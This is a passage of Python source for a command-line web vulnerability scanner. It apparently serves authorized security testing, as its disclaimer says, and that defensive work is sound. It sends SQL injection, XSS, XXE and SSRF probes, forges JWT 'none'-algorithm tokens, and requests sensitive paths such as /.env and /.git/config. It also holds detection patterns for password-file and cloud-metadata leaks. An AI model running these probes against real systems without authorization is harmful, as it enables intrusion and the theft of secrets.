                    if any(indicator in sqli_response.text.lower() for indicator in error_indicators):
                        self.log("Possible SQL injection vulnerability detected!", "warning")
                        self.add_vulnerability("CRITICAL", "SQL Injection",
                                              "Error-based SQL injection - database errors in response",
                                              {"test_url": sqli_test})
                    else:
                        self.log("No obvious SQL injection vulnerabilities", "success")
                except:
                    pass

        except requests.RequestException as e:
            self.log(f"OWASP scan error: {e}", "error")
            results['error'] = str(e)

        return results

    def scan_information_disclosure(self) -> Dict[str, Any]:
        """Scan for information disclosure issues"""
        console.print("\n[bold cyan]🔍 Information Disclosure Scan[/bold cyan]")
        results = {'found_files': []}

        # Common sensitive files/directories
        sensitive_paths = [
            '/.git/config',
            '/.env',
            '/config.php',
            '/.htaccess',
            '/robots.txt',
            '/sitemap.xml',
            '/admin',
            '/backup',
            '/.DS_Store',
            '/web.config',
            '/.gitlab-ci.yml',
            '/docker-compose.yml'
        ]

        base_url = self.target_url.rstrip('/')

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Checking for exposed files...", total=len(sensitive_paths))

            for path in sensitive_paths:
                try:
                    url = base_url + path
                    response = requests.get(url, timeout=5, allow_redirects=False)

                    if response.status_code == 200:
                        self.log(f"Found exposed file: [yellow]{path}[/yellow]", "warning")
                        results['found_files'].append(path)

                        severity = "CRITICAL" if path in ['/.env', '/.git/config'] else "MEDIUM"
                        self.add_vulnerability(severity, "Information Disclosure",
                                              f"Sensitive file exposed: {path}",
                                              {"url": url, "status_code": response.status_code})
                    elif self.verbose:
                        self.log(f"Not found: {path} (Status: {response.status_code})", "info")

                except requests.RequestException:
                    if self.verbose:
                        self.log(f"Could not check: {path}", "info")

                progress.update(task, advance=1)

        # Check server header
        try:
            response = requests.get(self.target_url, timeout=10)
            if 'Server' in response.headers:
                server = response.headers['Server']
                self.log(f"Server header exposed: [yellow]{server}[/yellow]", "warning")
                self.add_vulnerability("LOW", "Information Disclosure",
                                      f"Server version disclosed: {server}",
                                      {"server": server})

            if 'X-Powered-By' in response.headers:
                powered_by = response.headers['X-Powered-By']
                self.log(f"X-Powered-By header exposed: [yellow]{powered_by}[/yellow]", "warning")
                self.add_vulnerability("LOW", "Information Disclosure",
                                      f"Technology stack disclosed: {powered_by}",
                                      {"powered_by": powered_by})
        except:
            pass

        return results

    def scan_advanced_sqli(self) -> Dict[str, Any]:
        """Advanced SQL injection testing with multiple techniques"""
        console.print("\n[bold cyan]💉 Advanced SQL Injection Scan[/bold cyan]")
        results = {'vulnerabilities': []}

        payloads = PayloadManager.get_sqli_payloads()
        test_targets = []

        # Collect test targets from discovered URLs and forms
        if self.discovered_urls:
            for url in self.discovered_urls[:20]:  # Limit to avoid too many tests
                parsed = urlparse(url)
                if parsed.query:
                    test_targets.append(('url', url))

        if self.discovered_forms:
            for form in self.discovered_forms[:10]:
                test_targets.append(('form', form))

        # If no crawl data, test the main URL
        if not test_targets:
            test_targets.append(('url', self.target_url + '?id=1'))

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Testing for SQL injection...", total=len(test_targets))

            for target_type, target in test_targets:
                if target_type == 'url':
                    parsed = urlparse(target)
                    params = parse_qs(parsed.query)

                    for param in params.keys():
                        # Test error-based SQLi
                        for payload in payloads['error_based'][:5]:
                            try:
                                test_url = target.replace(f"{param}={params[param][0]}", f"{param}={payload}")
                                response = requests.get(test_url, timeout=5)

                                error_indicators = [
                                    'sql syntax', 'mysql', 'sqlite', 'postgresql', 'ora-',
                                    'syntax error', 'unclosed quotation', 'quoted string',
                                    'microsoft sql', 'odbc', 'jdbc', 'oracle'
                                ]

                                response_lower = response.text.lower()
                                if any(indicator in response_lower for indicator in error_indicators):
                                    self.log(f"SQL Injection found in parameter '{param}'!", "warning")
                                    self.add_vulnerability(
                                        "CRITICAL", "SQL Injection",
                                        f"Error-based SQL injection in parameter '{param}'",
                                        {
                                            "url": test_url,
                                            "parameter": param,
                                            "payload": payload,
                                            "technique": "error-based"
                                        }
                                    )
                                    results['vulnerabilities'].append({
                                        'param': param,
                                        'url': target,
                                        'type': 'error-based'
                                    })
                                    break  # Stop testing this param once found
                            except:
                                pass

                        # Test boolean-based SQLi
                        try:
                            true_payload = "1 AND 1=1"
                            false_payload = "1 AND 1=2"

                            true_url = target.replace(f"{param}={params[param][0]}", f"{param}={true_payload}")
                            false_url = target.replace(f"{param}={params[param][0]}", f"{param}={false_payload}")

                            true_response = requests.get(true_url, timeout=5)
                            false_response = requests.get(false_url, timeout=5)

                            # If responses differ significantly, likely boolean-based SQLi
                            if len(true_response.text) != len(false_response.text):
                                size_diff = abs(len(true_response.text) - len(false_response.text))
                                if size_diff > 100:  # Significant difference
                                    self.log(f"Boolean-based SQL Injection in '{param}'!", "warning")
                                    self.add_vulnerability(
                                        "CRITICAL", "SQL Injection",
                                        f"Boolean-based SQL injection in parameter '{param}'",
                                        {
                                            "url": target,
                                            "parameter": param,
                                            "technique": "boolean-based",
                                            "response_diff": size_diff
                                        }
                                    )
                        except:
                            pass

                        # Test time-based SQLi
                        for payload in payloads['time_based'][:2]:
                            try:
                                test_url = target.replace(f"{param}={params[param][0]}", f"{param}={payload}")
                                start_time = time.time()
                                requests.get(test_url, timeout=10)
                                elapsed = time.time() - start_time

                                if elapsed >= 4:  # If response took ~5 seconds
                                    self.log(f"Time-based SQL Injection in '{param}'!", "warning")
                                    self.add_vulnerability(
                                        "CRITICAL", "SQL Injection",
                                        f"Time-based SQL injection in parameter '{param}'",
                                        {
                                            "url": target,
                                            "parameter": param,
                                            "payload": payload,
                                            "technique": "time-based",
                                            "delay": elapsed
                                        }
                                    )
                                    break
                            except requests.Timeout:
                                # Timeout might indicate time-based SQLi
                                self.log(f"Possible time-based SQL Injection in '{param}'", "warning")
                            except:
                                pass

                progress.update(task, advance=1)

        if not results['vulnerabilities']:
            self.log("No SQL injection vulnerabilities detected", "success")

        return results

    def scan_advanced_xss(self) -> Dict[str, Any]:
        """Advanced XSS testing in multiple contexts"""
        console.print("\n[bold cyan]🎯 Advanced XSS Scan[/bold cyan]")
        results = {'vulnerabilities': []}

        payloads = PayloadManager.get_xss_payloads()
        test_targets = []

        # Collect test targets
        if self.discovered_urls:
            for url in self.discovered_urls[:15]:
                parsed = urlparse(url)
                if parsed.query:
                    test_targets.append(('url', url))

        if self.discovered_forms:
            for form in self.discovered_forms[:10]:
                test_targets.append(('form', form))

        if not test_targets:
            test_targets.append(('url', self.target_url + '?q=test'))

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Testing for XSS...", total=len(test_targets))

            for target_type, target in test_targets:
                if target_type == 'url':
                    parsed = urlparse(target)
                    params = parse_qs(parsed.query)

                    for param in params.keys():
                        # Test HTML context XSS
                        for payload in payloads['html_context'][:3]:
                            try:
                                test_url = target.replace(f"{param}={params[param][0]}", f"{param}={payload}")
                                response = requests.get(test_url, timeout=5)

                                # Check if payload is reflected
                                if payload in response.text or payload.replace("'", "&#39;") in response.text:
                                    # Check if CSP is blocking
                                    csp = response.headers.get('Content-Security-Policy', '')
                                    if not csp or 'unsafe-inline' in csp:
                                        self.log(f"XSS vulnerability in parameter '{param}'!", "warning")
                                        self.add_vulnerability(
                                            "HIGH", "Cross-Site Scripting (XSS)",
                                            f"Reflected XSS in parameter '{param}'",
                                            {
                                                "url": test_url,
                                                "parameter": param,
                                                "payload": payload,
                                                "context": "HTML",
                                                "csp_present": bool(csp)
                                            }
                                        )
                                        results['vulnerabilities'].append({
                                            'param': param,
                                            'url': target,
                                            'context': 'HTML'
                                        })
                                        break
                            except:
                                pass

                        # Test bypass filters
                        for payload in payloads['bypass_filters'][:2]:
                            try:
                                test_url = target.replace(f"{param}={params[param][0]}", f"{param}={payload}")
                                response = requests.get(test_url, timeout=5)

                                if 'alert' in response.text and '<script>' in response.text.lower():
                                    self.log(f"XSS filter bypass possible in '{param}'!", "warning")
                                    self.add_vulnerability(
                                        "HIGH", "Cross-Site Scripting (XSS)",
                                        f"XSS with filter bypass in parameter '{param}'",
                                        {
                                            "url": test_url,
                                            "parameter": param,
                                            "payload": payload,
                                            "context": "Filter Bypass"
                                        }
                                    )
                                    break
                            except:
                                pass

                elif target_type == 'form':
                    # Test forms for stored XSS
                    form = target
                    for payload_context in ['html_context', 'attribute_context']:
                        for payload in payloads[payload_context][:2]:
                            try:
                                form_data = {}
                                for input_field in form['inputs']:
                                    if input_field['type'] not in ['submit', 'button', 'hidden']:
                                        form_data[input_field['name']] = payload
                                    else:
                                        form_data[input_field['name']] = input_field.get('value', '')

                                if form['method'] == 'POST':
                                    response = requests.post(form['action'], data=form_data, timeout=5)
                                else:
                                    response = requests.get(form['action'], params=form_data, timeout=5)

                                if payload in response.text:
                                    self.log(f"Possible stored XSS in form at {form['page_url']}!", "warning")
                                    self.add_vulnerability(
                                        "HIGH", "Cross-Site Scripting (XSS)",
                                        f"Potential stored XSS in form",
                                        {
                                            "form_url": form['page_url'],
                                            "action": form['action'],
                                            "payload": payload,
                                            "context": payload_context
                                        }
                                    )
                                    break
                            except:
                                pass

                progress.update(task, advance=1)

        if not results['vulnerabilities']:
            self.log("No XSS vulnerabilities detected", "success")

        return results

    def scan_xxe(self) -> Dict[str, Any]:
        """Test for XXE (XML External Entity) vulnerabilities"""
        console.print("\n[bold cyan]📄 XXE Vulnerability Scan[/bold cyan]")
        results = {'vulnerabilities': []}

        payloads = PayloadManager.get_xxe_payloads()
        test_urls = [self.target_url]

        if self.discovered_urls:
            # Test endpoints that might accept XML
            test_urls.extend([url for url in self.discovered_urls[:10] if 'api' in url or 'xml' in url])

        with console.status("[bold blue]Testing for XXE vulnerabilities..."):
            for url in test_urls:
                for payload in payloads[:2]:  # Limit payload tests
                    try:
                        headers = {'Content-Type': 'application/xml'}
                        response = requests.post(url, data=payload, headers=headers, timeout=5)

                        # Check for XXE indicators
                        xxe_indicators = ['root:', 'bin/bash', 'windows', 'for 16-bit', 'passwd']
                        if any(indicator in response.text.lower() for indicator in xxe_indicators):
                            self.log(f"XXE vulnerability detected at {url}!", "warning")
                            self.add_vulnerability(
                                "CRITICAL", "XML External Entity (XXE)",
                                f"XXE vulnerability allows file disclosure",
                                {
                                    "url": url,
                                    "payload": payload[:100]
                                }
                            )
                            results['vulnerabilities'].append({'url': url})
                            break
                    except:
                        pass

        if not results['vulnerabilities']:
            self.log("No XXE vulnerabilities detected", "success")

        return results

    def scan_ssrf(self) -> Dict[str, Any]:
        """Test for SSRF (Server-Side Request Forgery) vulnerabilities"""
        console.print("\n[bold cyan]🌐 SSRF Vulnerability Scan[/bold cyan]")
        results = {'vulnerabilities': []}

        payloads = PayloadManager.get_ssrf_payloads()
        test_targets = []

        # Look for URL parameters that might be vulnerable
        if self.discovered_urls:
            for url in self.discovered_urls[:15]:
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                for param in params.keys():
                    if any(keyword in param.lower() for keyword in ['url', 'uri', 'path', 'redirect', 'link', 'src', 'dest']):
                        test_targets.append((url, param))

        if not test_targets:
            # Try common parameter names
            for param in ['url', 'uri', 'redirect']:
                test_targets.append((self.target_url, param))

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Testing for SSRF...", total=len(test_targets))

            for target_url, param in test_targets:
                for payload in payloads[:5]:  # Limit tests
                    try:
                        # Add parameter with SSRF payload
                        separator = '&' if '?' in target_url else '?'
                        test_url = f"{target_url}{separator}{param}={payload}"

                        response = requests.get(test_url, timeout=5)

                        # Check for SSRF indicators
                        ssrf_indicators = [
                            'ami-id', 'instance-id', 'local-hostname',  # AWS metadata
                            'computeMetadata', 'instance/hostname',  # GCP
                            'root:', 'bin/bash',  # File disclosure
                        ]

                        if any(indicator in response.text for indicator in ssrf_indicators):
                            self.log(f"SSRF vulnerability in parameter '{param}'!", "warning")
                            self.add_vulnerability(
                                "CRITICAL", "Server-Side Request Forgery (SSRF)",
                                f"SSRF vulnerability in parameter '{param}'",
                                {
                                    "url": target_url,
                                    "parameter": param,
                                    "payload": payload
                                }
                            )
                            results['vulnerabilities'].append({
                                'url': target_url,
                                'param': param
                            })
                            break
                    except:
                        pass

                progress.update(task, advance=1)

        if not results['vulnerabilities']:
            self.log("No SSRF vulnerabilities detected", "success")

        return results

    def scan_cookies(self) -> Dict[str, Any]:
        """Analyze cookie security attributes"""
        console.print("\n[bold cyan]🍪 Cookie Security Scan[/bold cyan]")
        results = {'cookies': [], 'vulnerabilities': []}

        try:
            with console.status("[bold blue]Analyzing cookies..."):
                response = requests.get(self.target_url, timeout=10)
                cookies = response.cookies

                if not cookies:
                    self.log("No cookies found", "info")
                    return results

                # Create table for cookie analysis
                table = Table(title="Cookie Security Analysis", box=box.ROUNDED)
                table.add_column("Cookie Name", style="cyan")
                table.add_column("Secure", justify="center")
                table.add_column("HttpOnly", justify="center")
                table.add_column("SameSite", justify="center")
                table.add_column("Issues", style="yellow")

                for cookie in cookies:
                    issues = []
                    cookie_info = {
                        'name': cookie.name,
                        'secure': cookie.secure,
                        'httponly': cookie.has_nonstandard_attr('HttpOnly'),
                        'samesite': cookie.get_nonstandard_attr('SameSite', 'None')
                    }
                    results['cookies'].append(cookie_info)

                    # Check Secure flag
                    if self.scheme == 'https' and not cookie.secure:
                        issues.append("Missing Secure flag")
                        self.add_vulnerability(
                            "MEDIUM", "Cookie Security",
                            f"Cookie '{cookie.name}' missing Secure flag on HTTPS site",
                            {"cookie": cookie.name}
                        )

                    # Check HttpOnly flag
                    if not cookie.has_nonstandard_attr('HttpOnly'):
                        issues.append("Missing HttpOnly")
                        self.add_vulnerability(
                            "MEDIUM", "Cookie Security",
                            f"Cookie '{cookie.name}' missing HttpOnly flag - vulnerable to XSS theft",
                            {"cookie": cookie.name}
                        )

                    # Check SameSite
                    samesite = cookie.get_nonstandard_attr('SameSite', None)
                    if not samesite:
                        issues.append("Missing SameSite")
                        self.add_vulnerability(
                            "MEDIUM", "Cookie Security",
                            f"Cookie '{cookie.name}' missing SameSite attribute - vulnerable to CSRF",
                            {"cookie": cookie.name}
                        )

                    table.add_row(
                        cookie.name,
                        "[green]✓[/green]" if cookie.secure else "[red]✗[/red]",
                        "[green]✓[/green]" if cookie.has_nonstandard_attr('HttpOnly') else "[red]✗[/red]",
                        samesite or "[red]None[/red]",
                        ", ".join(issues) if issues else "[green]Secure[/green]"
                    )

                console.print(table)

        except requests.RequestException as e:
            self.log(f"Cookie scan error: {e}", "error")

        return results

    def scan_csrf(self) -> Dict[str, Any]:
        """Check for CSRF protection in forms"""
        console.print("\n[bold cyan]🛡️  CSRF Protection Scan[/bold cyan]")
        results = {'forms_checked': 0, 'vulnerabilities': []}

        if not self.discovered_forms:
            self.log("No forms discovered - run crawl first", "warning")
            return results

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Analyzing forms for CSRF protection...", total=len(self.discovered_forms))

            for form in self.discovered_forms:
                results['forms_checked'] += 1

                # Check for CSRF tokens in form
                has_csrf_token = False
                csrf_token_names = ['csrf', 'csrf_token', '_csrf', 'token', '_token', 'authenticity_token']

                for input_field in form['inputs']:
                    if input_field['name'] and any(token_name in input_field['name'].lower() for token_name in csrf_token_names):
                        has_csrf_token = True
                        break

                # Check if form modifies state (POST, PUT, DELETE)
                if form['method'] in ['POST', 'PUT', 'DELETE'] and not has_csrf_token:
                    self.log(f"Form without CSRF protection: {form['page_url']}", "warning")
                    self.add_vulnerability(
                        "MEDIUM", "CSRF",
                        f"Form at {form['page_url']} lacks CSRF token protection",
                        {
                            "form_url": form['page_url'],
                            "action": form['action'],
                            "method": form['method']
                        }
                    )
                    results['vulnerabilities'].append({
                        'url': form['page_url'],
                        'action': form['action']
                    })

                progress.update(task, advance=1)

        if results['vulnerabilities']:
            self.log(f"Found {len(results['vulnerabilities'])} forms without CSRF protection", "warning")
        else:
            self.log("All forms have CSRF protection", "success")

        return results

    def scan_jwt(self) -> Dict[str, Any]:
        """Analyze JWT tokens if present"""
        console.print("\n[bold cyan]🔑 JWT Token Analysis[/bold cyan]")
        results = {'tokens_found': [], 'vulnerabilities': []}

        try:
            with console.status("[bold blue]Looking for JWT tokens..."):
                response = requests.get(self.target_url, timeout=10)

                # Check cookies for JWT
                jwt_tokens = []
                for cookie in response.cookies:
                    if '.' in cookie.value and cookie.value.count('.') >= 2:
                        # Might be JWT
                        jwt_tokens.append(('cookie', cookie.name, cookie.value))

                # Check Authorization header
                auth_header = response.headers.get('Authorization', '')
                if 'Bearer' in auth_header:
                    token = auth_header.replace('Bearer ', '').strip()
                    if '.' in token and token.count('.') >= 2:
                        jwt_tokens.append(('header', 'Authorization', token))

                if not jwt_tokens:
                    self.log("No JWT tokens found", "info")
                    return results

                for source, name, token in jwt_tokens:
                    try:
                        # Decode without verification to analyze
                        header = jwt.get_unverified_header(token)
                        payload = jwt.decode(token, options={"verify_signature": False})

                        results['tokens_found'].append({
                            'source': source,
                            'name': name,
                            'algorithm': header.get('alg'),
                            'payload': payload
                        })

                        self.log(f"JWT token found in {source}: {name}", "info")
                        console.print(f"  Algorithm: [cyan]{header.get('alg')}[/cyan]")

                        # Check for weak algorithms
                        weak_algorithms = ['none', 'None', 'NONE', 'HS256']
                        if header.get('alg') in weak_algorithms:
                            self.log(f"Weak JWT algorithm: {header.get('alg')}", "warning")
                            self.add_vulnerability(
                                "HIGH", "JWT Security",
                                f"JWT uses weak/insecure algorithm: {header.get('alg')}",
                                {
                                    "source": source,
                                    "token_name": name,
                                    "algorithm": header.get('alg')
                                }
                            )
                            results['vulnerabilities'].append({
                                'issue': 'weak_algorithm',
                                'algorithm': header.get('alg')
                            })

                        # Check for missing expiration
                        if 'exp' not in payload:
                            self.log("JWT missing expiration claim", "warning")
                            self.add_vulnerability(
                                "MEDIUM", "JWT Security",
                                "JWT token lacks expiration (exp) claim",
                                {
                                    "source": source,
                                    "token_name": name
                                }
                            )
                            results['vulnerabilities'].append({
                                'issue': 'missing_expiration'
                            })

                        # Test for 'none' algorithm bypass
                        try:
                            # Create token with 'none' algorithm
                            none_token = jwt.encode(payload, '', algorithm='none')
                            headers_with_none = {'Authorization': f'Bearer {none_token}'}
                            test_response = requests.get(self.target_url, headers=headers_with_none, timeout=5)

                            if test_response.status_code == 200:
                                self.log("JWT accepts 'none' algorithm - critical vulnerability!", "warning")
                                self.add_vulnerability(
                                    "CRITICAL", "JWT Security",
                                    "JWT signature verification can be bypassed with 'none' algorithm",
                                    {
                                        "source": source,
                                        "token_name": name
                                    }
                                )
                                results['vulnerabilities'].append({
                                    'issue': 'none_algorithm_bypass'
                                })
                        except:
                            pass

                    except jwt.DecodeError:
                        self.log(f"Invalid JWT format in {source}: {name}", "warning")
                    except Exception as e:
                        if self.verbose:
                            self.log(f"JWT analysis error: {e}", "error")

        except requests.RequestException as e:
            self.log(f"JWT scan error: {e}", "error")

        return results

    def print_summary(self):
        """Print scan summary with Rich formatting"""
        vulnerabilities = self.results['vulnerabilities']

        # Create summary panel
        console.print()
        console.rule("[bold cyan]Scan Summary", style="cyan")
        console.print()

        if not vulnerabilities:
            console.print(Panel(
                "[bold green]✓ No vulnerabilities detected![/bold green]",
                style="green",
                border_style="green"
            ))
            return

        # Count by severity
        severity_counts = {'CRITICAL': 0, 'HIGH': 0, 'MEDIUM': 0, 'LOW': 0}
        for vuln in vulnerabilities:
            severity_counts[vuln['severity']] += 1

        # Create summary table
        summary_table = Table(box=box.ROUNDED, show_header=False)
        summary_table.add_column("Metric", style="bold")
        summary_table.add_column("Count", justify="right")

        summary_table.add_row("Total Vulnerabilities", str(len(vulnerabilities)))
        summary_table.add_row("[red]Critical[/red]", f"[red]{severity_counts['CRITICAL']}[/red]")
        summary_table.add_row("[red]High[/red]", f"[red]{severity_counts['HIGH']}[/red]")
        summary_table.add_row("[yellow]Medium[/yellow]", f"[yellow]{severity_counts['MEDIUM']}[/yellow]")
        summary_table.add_row("[blue]Low[/blue]", f"[blue]{severity_counts['LOW']}[/blue]")

        console.print(summary_table)
        console.print()

        # Create vulnerabilities table with CVSS scores
        vuln_table = Table(title="Vulnerability Details", box=box.ROUNDED)
        vuln_table.add_column("#", style="dim", width=3)
        vuln_table.add_column("Severity", justify="center", width=10)
        vuln_table.add_column("CVSS", justify="center", width=6)
        vuln_table.add_column("Type", style="cyan", width=25)
        vuln_table.add_column("Description")

        report_gen = ReportGenerator()
        for i, vuln in enumerate(vulnerabilities, 1):
            severity = vuln['severity']
            severity_color = "red" if severity in ['CRITICAL', 'HIGH'] else "yellow" if severity == 'MEDIUM' else "blue"

            # Calculate CVSS score
            cvss_score, cvss_severity = report_gen.calculate_cvss_score(vuln['type'], vuln['severity'])

            vuln_table.add_row(
                str(i),
                f"[{severity_color}]{severity}[/{severity_color}]",
                f"[{severity_color}]{cvss_score}[/{severity_color}]",
                vuln['type'],
                vuln['description'][:80] + "..." if len(vuln['description']) > 80 else vuln['description']
            )

        console.print(vuln_table)

        # Print remediation summary
        console.print("\n[bold cyan]Top Remediation Priorities:[/bold cyan]")
        critical_high = [v for v in vulnerabilities if v['severity'] in ['CRITICAL', 'HIGH']]
        if critical_high:
            for i, vuln in enumerate(critical_high[:3], 1):  # Show top 3
                remediation = report_gen.get_remediation(vuln['type'])
                console.print(f"\n[bold]{i}. {vuln['type']}[/bold]")
                console.print(f"   {remediation[:200]}...")
        else:
            console.print("[green]No critical or high severity issues found.[/green]")

    def export_results(self, output_file: Path):
        """Export results to JSON file"""
        try:
            with open(output_file, 'w') as f:
                json.dump(self.results, f, indent=2)
            console.print(f"\n[green]✓[/green] Results exported to [cyan]{output_file}[/cyan]")
        except Exception as e:
            console.print(f"[red]✗[/red] Failed to export results: {e}")

    def generate_html_report(self, output_file: Path):
        """Generate HTML report"""
        report_gen = ReportGenerator()
        if report_gen.generate_html(self.results, output_file):
            console.print(f"\n[green]✓[/green] HTML report generated: [cyan]{output_file}[/cyan]")
        else:
            console.print(f"[red]✗[/red] Failed to generate HTML report")

    def generate_pdf_report(self, output_file: Path):
        """Generate PDF report"""
        report_gen = ReportGenerator()
        if report_gen.generate_pdf(self.results, output_file):
            console.print(f"\n[green]✓[/green] PDF report generated: [cyan]{output_file}[/cyan]")
        else:
            console.print(f"[red]✗[/red] Failed to generate PDF report")


def show_disclaimer():
    """Show usage disclaimer"""
    disclaimer = Panel(
        "[yellow bold]⚠️  WARNING[/yellow bold]\n\n"
        "This tool is for [bold]authorized security testing only[/bold].\n"
        "Unauthorized testing may be illegal and unethical.\n\n"
        "Always obtain explicit permission before testing any system.",
        title="Security Notice",
        border_style="yellow"
    )
    console.print(disclaimer)
    console.print()


@app.command()
def scan(
    target: str = typer.Argument(..., help="Target URL to scan (e.g., https://example.com)"),
    verbose: bool = typer.Option(False, "--verbose", "-v", help="Enable verbose output"),
    output: Optional[Path] = typer.Option(None, "--output", "-o", help="Export results to JSON file"),
    html_report: Optional[Path] = typer.Option(None, "--html-report", help="Generate HTML report"),
    pdf_report: Optional[Path] = typer.Option(None, "--pdf-report", help="Generate PDF report"),

    # Scan options
    ssl_only: bool = typer.Option(False, "--ssl-only", help="Only scan SSL/TLS"),
    headers_only: bool = typer.Option(False, "--headers-only", help="Only scan security headers"),
    owasp_only: bool = typer.Option(False, "--owasp-only", help="Only scan OWASP vulnerabilities"),
    info_only: bool = typer.Option(False, "--info-only", help="Only scan information disclosure"),

    # Advanced scan options
    crawl: bool = typer.Option(True, "--crawl/--no-crawl", help="Enable/disable crawling"),
    crawl_depth: int = typer.Option(2, "--crawl-depth", help="Maximum crawl depth (default: 2)"),
    advanced_sqli: bool = typer.Option(True, "--advanced-sqli/--no-advanced-sqli", help="Advanced SQL injection testing"),
    advanced_xss: bool = typer.Option(True, "--advanced-xss/--no-advanced-xss", help="Advanced XSS testing"),
    xxe: bool = typer.Option(True, "--xxe/--no-xxe", help="XXE vulnerability testing"),
    ssrf: bool = typer.Option(True, "--ssrf/--no-ssrf", help="SSRF vulnerability testing"),
    cookies: bool = typer.Option(True, "--cookies/--no-cookies", help="Cookie security testing"),
    csrf: bool = typer.Option(True, "--csrf/--no-csrf", help="CSRF protection testing"),
    jwt: bool = typer.Option(True, "--jwt/--no-jwt", help="JWT security testing"),

    # Performance options
    delay: float = typer.Option(0.5, "--delay", help="Delay between requests in seconds"),
    timeout: int = typer.Option(10, "--timeout", help="Request timeout in seconds"),
    threads: int = typer.Option(5, "--threads", "-t", help="Number of concurrent threads (default: 5)"),

    # Enterprise options (NEW)
    proxy: Optional[str] = typer.Option(None, "--proxy", help="HTTP/HTTPS proxy (e.g., http://127.0.0.1:8080)"),
    no_verify_ssl: bool = typer.Option(False, "--no-verify-ssl", help="Disable SSL certificate verification"),
    auth_type: Optional[str] = typer.Option(None, "--auth-type", help="Authentication type: basic, bearer, form"),
    auth_username: Optional[str] = typer.Option(None, "--auth-username", help="Username for authentication"),
    auth_password: Optional[str] = typer.Option(None, "--auth-password", help="Password for authentication"),
    auth_token: Optional[str] = typer.Option(None, "--auth-token", help="Bearer token for authentication"),
    custom_header: Optional[List[str]] = typer.Option(None, "--header", "-H", help="Custom headers (format: 'Name: Value')"),

    # Scan profiles
    quick: bool = typer.Option(False, "--quick", help="Quick scan (shallow crawl, fewer payloads)"),
    standard: bool = typer.Option(False, "--standard", help="Standard scan (default settings)"),
    deep: bool = typer.Option(False, "--deep", help="Deep scan (comprehensive testing)"),
):
    """
    Run security scans against a target website.

    Examples:

        Basic scan:
        $ python scanner.py scan https://example.com

        Deep scan with HTML report:
        $ python scanner.py scan https://example.com --deep --html-report report.html

        Quick scan with JSON export:
        $ python scanner.py scan https://example.com --quick -o results.json

        Advanced testing with PDF report:
        $ python scanner.py scan https://example.com --pdf-report report.pdf
    """
    show_disclaimer()

    # Apply scan profile settings
    if quick:
        crawl_depth = 1
        delay = 0.2
        advanced_sqli = False
        advanced_xss = False
        xxe = False
        ssrf = False
        console.print("[yellow]Quick scan mode enabled[/yellow]\n")
    elif deep:
        crawl_depth = 3
        delay = 0.8
        console.print("[yellow]Deep scan mode enabled - this may take a while[/yellow]\n")
    elif standard:
        console.print("[yellow]Standard scan mode enabled[/yellow]\n")

    # Parse custom headers
    custom_headers_dict = {}
    if custom_header:
        for header in custom_header:
            if ':' in header:
                key, value = header.split(':', 1)
                custom_headers_dict[key.strip()] = value.strip()

    # Prepare authentication credentials
    auth_credentials = None
    if auth_type:
        if auth_type == 'basic' and auth_username and auth_password:
            auth_credentials = {'username': auth_username, 'password': auth_password}
        elif auth_type == 'bearer' and auth_token:
            auth_credentials = {'token': auth_token}
        elif auth_type == 'form' and auth_username and auth_password:
            auth_credentials = {'username': auth_username, 'password': auth_password}

    # Print scan header
    header_text = (
        f"[bold cyan]Target:[/bold cyan] {target}\n"
        f"[bold cyan]Time:[/bold cyan] {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        f"[bold cyan]Threads:[/bold cyan] {threads}\n"
        f"[bold cyan]Crawl Depth:[/bold cyan] {crawl_depth}\n"
        f"[bold cyan]Delay:[/bold cyan] {delay}s"
    )

    if proxy:
        header_text += f"\n[bold cyan]Proxy:[/bold cyan] {proxy}"
    if auth_type:
        header_text += f"\n[bold cyan]Auth:[/bold cyan] {auth_type}"
    if no_verify_ssl:
        header_text += "\n[bold yellow]SSL Verify:[/bold yellow] Disabled"

    console.print(Panel.fit(
        header_text,
        title="🔒 Security Scanner v2.0 - Enterprise Edition",
        border_style="cyan"
    ))

    # Initialize scanner with enterprise options
    scanner = SecurityScanner(
        target,
        verbose=verbose,
        crawl_depth=crawl_depth,
        crawl_delay=delay,
        threads=threads,
        timeout=timeout,
        proxy=proxy,
        verify_ssl=not no_verify_ssl,
        auth_type=auth_type,
        auth_credentials=auth_credentials,
        custom_headers=custom_headers_dict if custom_headers_dict else None
    )

    # Run specific scans or full scan
    if ssl_only:
        scanner.scan_ssl_tls()
    elif headers_only:
        scanner.scan_security_headers()
    elif owasp_only:
        scanner.scan_owasp_vulnerabilities()
    elif info_only:
        scanner.scan_information_disclosure()
    else:
        # Full scan with all enabled modules
        # Crawl first if enabled
        if crawl:
            scanner.crawl_site()

        # Core scans
        scanner.scan_ssl_tls()
        scanner.scan_security_headers()

        # Legacy OWASP scan (basic)
        scanner.scan_owasp_vulnerabilities()

        # Advanced injection testing
        if advanced_sqli:
            scanner.scan_advanced_sqli()

        if advanced_xss:
            scanner.scan_advanced_xss()

        if xxe:
            scanner.scan_xxe()

        if ssrf:
            scanner.scan_ssrf()

        # Authentication and session testing
        if cookies:
            scanner.scan_cookies()

        if csrf and scanner.discovered_forms:
            scanner.scan_csrf()

        if jwt:
            scanner.scan_jwt()

        # Information disclosure
        scanner.scan_information_disclosure()

    # Print summary
    scanner.print_summary()

    # Export results in various formats
    if output:
        scanner.export_results(output)

    if html_report:
        scanner.generate_html_report(html_report)

    if pdf_report:
        scanner.generate_pdf_report(pdf_report)


@app.command()
def version():
    """Show version information"""
    console.print("[bold cyan]Security Scanner[/bold cyan] v2.0.0 - Professional Edition")
    console.print("Built with [red]♥[/red] using Typer and Rich")
    console.print("\n[bold]Features:[/bold]")
    console.print("  • Advanced SQL Injection testing (error, boolean, time-based)")
    console.print("  • Comprehensive XSS detection (multiple contexts)")
    console.print("  • XXE and SSRF vulnerability testing")
    console.print("  • Web crawler for endpoint discovery")
    console.print("  • Authentication & session security testing")
    console.print("  • Professional HTML/PDF reporting with CVSS scoring")


@app.callback()
def callback():
    """
